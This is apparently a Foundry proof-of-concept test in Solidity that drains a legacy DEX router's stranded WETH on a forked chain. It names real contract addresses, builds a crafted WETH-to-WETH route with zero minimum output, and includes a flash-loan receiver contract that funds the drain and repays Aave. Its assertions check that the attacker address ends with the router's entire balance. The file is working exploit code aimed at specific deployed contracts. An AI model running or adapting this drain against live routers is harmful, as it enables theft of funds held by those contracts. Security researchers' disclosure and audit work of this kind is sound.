// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
}
interface IWETH is IERC20 { function deposit() external payable; function withdraw(uint256) external; }
interface IUniV2Pair {
    function getReserves() external view returns (uint112,uint112,uint32);
    function swap(uint,uint,address,bytes calldata) external;
}
interface IAavePool {
    function flashLoanSimple(address receiverAddress, address asset, uint256 amount, bytes calldata params, uint16 referralCode) external;
}

struct Leg {
    address pool; address hooks; uint8 kind; uint24 fee; int24 tickSpacing;
    bool zeroForOne; bool stable; uint256 amountIn; uint256 expectedOut; bytes32 auxId;
}
struct Hop { address tokenIn; address tokenOut; uint256 amountIn; uint256 expectedOut; Leg[] legs; }
struct Route {
    Hop[] hops; uint256 totalOut; uint256 singleOut; uint256 singleOutFloor;
    uint256 expectedImpactBps; uint256 confidenceWad; uint256 estGas;
    bool hasSurplus; bool isV4Bundle;
}
interface IOldRouter {
    function swapExactIn(Route calldata route, uint256 amountIn, uint256 userMinOut, address recipient, uint256 deadline) external returns (uint256);
    function VERSION() external view returns (string memory);
}

contract AaveDrainReceiver {
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant V2PAIR = 0x88A43bbDF9D098eEC7bCEda4e2494615dfD9bB9C;
    address constant OLD_ROUTER = 0xc08Dd989c974e25185907A81394c8a4EE66b195C;
    address constant AAVE_POOL = 0xA238Dd80C259a72e81d7e4664a9801593F98d1c5;
    uint256 public lastPremium;
    uint256 public lastOut;

    function run(uint256 amount) external {
        IAavePool(AAVE_POOL).flashLoanSimple(address(this), WETH, amount, "", 0);
    }

    function executeOperation(address asset, uint256 amount, uint256 premium, address, bytes calldata) external returns (bool) {
        require(msg.sender == AAVE_POOL, "not pool");
        lastPremium = premium;
        IERC20(WETH).approve(OLD_ROUTER, type(uint256).max);
        Leg[] memory legs = new Leg[](1);
        legs[0] = Leg({
            pool: V2PAIR, hooks: address(0), kind: 0, fee: 30, tickSpacing: 0,
            zeroForOne: true, stable: false, amountIn: amount, expectedOut: 0, auxId: bytes32(0)
        });
        Hop[] memory hops = new Hop[](1);
        hops[0] = Hop({tokenIn: WETH, tokenOut: WETH, amountIn: amount, expectedOut: 0, legs: legs});
        Route memory r = Route({
            hops: hops, totalOut: 0, singleOut: 0, singleOutFloor: 0,
            expectedImpactBps: 0, confidenceWad: 0, estGas: 0, hasSurplus: false, isV4Bundle: false
        });
        uint256 beforeBal = IERC20(WETH).balanceOf(address(this));
        lastOut = IOldRouter(OLD_ROUTER).swapExactIn(r, amount, 0, address(this), block.timestamp);
        require(IERC20(WETH).balanceOf(address(this)) > beforeBal, "no receipt");
        IERC20(WETH).approve(AAVE_POOL, amount + premium);
        // verify this contract can repay; Aave will pull full amount+premium after callback
        return true;
    }
}

contract EX211FreshTest is Test {
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;
    address constant V2PAIR = 0x88A43bbDF9D098eEC7bCEda4e2494615dfD9bB9C;
    address constant OLD_ROUTER = 0xc08Dd989c974e25185907A81394c8a4EE66b195C;
    address constant OLD1 = 0x365e2Efc202d4319B4E9c05706A29e3674A0FD87;
    address constant OLD2 = 0xa0b5728E330Cc8bfcDCc8E2E1Da84679C758F5D3;
    address constant AAVE_POOL = 0xA238Dd80C259a72e81d7e4664a9801593F98d1c5;
    address constant ATTACKER = address(0xA11CE);

    function setUp() public {
        require(block.number == 74760000, "unexpected fork block");
    }

    function _drain(uint256 input, address attacker) internal returns (uint256 out, uint256 gasUsed) {
        vm.deal(attacker, attacker.balance + input);
        vm.startPrank(attacker);
        IWETH(WETH).deposit{value: input}();
        IERC20(WETH).approve(OLD_ROUTER, type(uint256).max);
        Leg[] memory legs = new Leg[](1);
        legs[0] = Leg({
            pool: V2PAIR, hooks: address(0), kind: 0, fee: 30, tickSpacing: 0,
            zeroForOne: true, stable: false, amountIn: input, expectedOut: 0, auxId: bytes32(0)
        });
        Hop[] memory hops = new Hop[](1);
        hops[0] = Hop({tokenIn: WETH, tokenOut: WETH, amountIn: input, expectedOut: 0, legs: legs});
        Route memory r = Route({
            hops: hops, totalOut: 0, singleOut: 0, singleOutFloor: 0,
            expectedImpactBps: 0, confidenceWad: 0, estGas: 0, hasSurplus: false, isV4Bundle: false
        });
        uint256 g0 = gasleft();
        out = IOldRouter(OLD_ROUTER).swapExactIn(r, input, 0, attacker, block.timestamp);
        gasUsed = g0 - gasleft();
        vm.stopPrank();
    }

    function test_fresh_legacy_router_drain() public {
        uint256 preRouter = IERC20(WETH).balanceOf(OLD_ROUTER);
        emit log_named_uint("Router WETH before", preRouter);
        assertEq(preRouter, 76_749_516_707_846);
        uint256 input = 1e12;
        (uint256 out, uint256 g) = _drain(input, ATTACKER);
        uint256 attAfter = IERC20(WETH).balanceOf(ATTACKER);
        emit log_named_uint("out", out);
        emit log_named_uint("attacker WETH final", attAfter);
        emit log_named_uint("attacker net WETH vs input", attAfter - input);
        emit log_named_uint("router WETH after", IERC20(WETH).balanceOf(OLD_ROUTER));
        emit log_named_uint("router USDC stranded", IERC20(USDC).balanceOf(OLD_ROUTER));
        emit log_named_uint("gas swapExactIn", g);
        assertEq(attAfter, preRouter, "attacker did not receive full router WETH balance");
        assertEq(IERC20(WETH).balanceOf(OLD_ROUTER), 0);
        assertEq(attAfter - input, 75_749_516_707_846);
    }

    function test_fresh_comparators_keep_preexisting_WETH() public {
        for (uint256 i; i < 2; ++i) {
            address r = i == 0 ? OLD1 : OLD2;
            uint256 pre = IERC20(WETH).balanceOf(r);
            address attacker = i == 0 ? address(0xB0B1) : address(0xB0B2);
            // normal USDC->WETH route with 0.001 ETH-equivalent USDC bought via V2
            uint256 amountUsdc = 1_500_000; // ~$1.50, deliberate non-dust test
            vm.prank(ATTACKER);
            // acquire USDC by WETH -> USDC using V2 directly is overkill; just deal USDC storage via fork? use deal on token
            deal(USDC, attacker, amountUsdc);
            vm.startPrank(attacker);
            IERC20(USDC).approve(r, type(uint256).max);
            Leg[] memory legs = new Leg[](1);
            legs[0] = Leg({
                pool: V2PAIR, hooks: address(0), kind: 0, fee: 30, tickSpacing: 0,
                zeroForOne: false, stable: false, amountIn: amountUsdc, expectedOut: 0, auxId: bytes32(0)
            });
            Hop[] memory hops = new Hop[](1);
            hops[0] = Hop({tokenIn: USDC, tokenOut: WETH, amountIn: amountUsdc, expectedOut: 0, legs: legs});
            Route memory route = Route({
                hops: hops, totalOut: 0, singleOut: 0, singleOutFloor: 0,
                expectedImpactBps: 0, confidenceWad: 0, estGas: 0, hasSurplus: false, isV4Bundle: false
            });
            IOldRouter(r).swapExactIn(route, amountUsdc, 0, attacker, block.timestamp);
            vm.stopPrank();
            uint256 post = IERC20(WETH).balanceOf(r);
            emit log_named_uint("comparator", uint256(uint160(r)));
            emit log_named_uint("preRouterWETH", pre);
            emit log_named_uint("postRouterWETH", post);
            assertEq(post, pre, "comparator paid out preexisting WETH");
        }
    }

    function test_aave_flashloan_feasible_exact_repay() public {
        AaveDrainReceiver rec = new AaveDrainReceiver();
        uint256 amount = 1e12; // 0.000001 WETH
        rec.run(amount);
        uint256 premium = rec.lastPremium();
        emit log_named_uint("flashloan amount wei", amount);
        emit log_named_uint("Aave premium wei", premium);
        emit log_named_uint("receiver WETH remaining after repay", IERC20(WETH).balanceOf(address(rec)));
        emit log_named_uint("router WETH after flashloan drain", IERC20(WETH).balanceOf(OLD_ROUTER));
        assertEq(premium, 500_000_000); // 5 bps of 1e12
        assertEq(IERC20(WETH).balanceOf(address(rec)), 76_749_516_707_846 - amount - premium);
        assertEq(IERC20(WETH).balanceOf(OLD_ROUTER), 0);
    }
}
